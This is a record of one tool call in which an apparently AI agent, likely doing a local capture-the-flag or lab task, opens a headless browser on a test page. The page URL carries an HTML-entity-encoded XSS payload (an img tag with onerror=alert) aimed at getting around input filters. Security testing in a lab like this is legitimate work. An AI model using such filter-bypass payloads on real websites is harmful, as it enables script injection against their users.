# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, check if browser renders entity-encoded img tag and fires alert('XSS'); success if alert dialog captured or DOM shows executed JS","directly_call_identifier":"open_entity_payload_page","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":15,"url":"http://127.0.0.1:32801/page?name=%26%2360%3Bimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%26%2362%3B"}}
```

